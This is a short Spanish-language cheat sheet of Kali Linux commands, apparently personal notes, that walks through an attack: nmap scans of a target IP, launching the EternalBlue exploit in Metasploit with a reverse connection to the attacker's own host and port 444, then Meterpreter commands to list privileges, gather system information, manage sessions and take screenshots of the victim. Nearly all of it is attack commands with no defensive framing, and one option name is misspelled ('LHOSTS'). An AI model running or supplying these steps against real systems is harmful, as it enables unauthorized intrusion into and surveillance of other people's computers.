# Comandos Kali

    sudo nmap -sV "ip objetivo"

    sudo nmap -sX "ip objetivo con mascara"

    sudo msfdb init
    msfconsole

en msf

    search eternalblue
    use "opcion deseada"

configurar el payload

    set RHOSTS "ip objetivo"
    set LHOSTS "ip propia"
    set lport 444
    run

en el meterpreter 

    getprivs
    sysinfo
    background

en el exploit del background

    sessions -l
    set SESSION 4
    run

ya empieza a dar ordenes de lo que quiere hacer

    screenshot
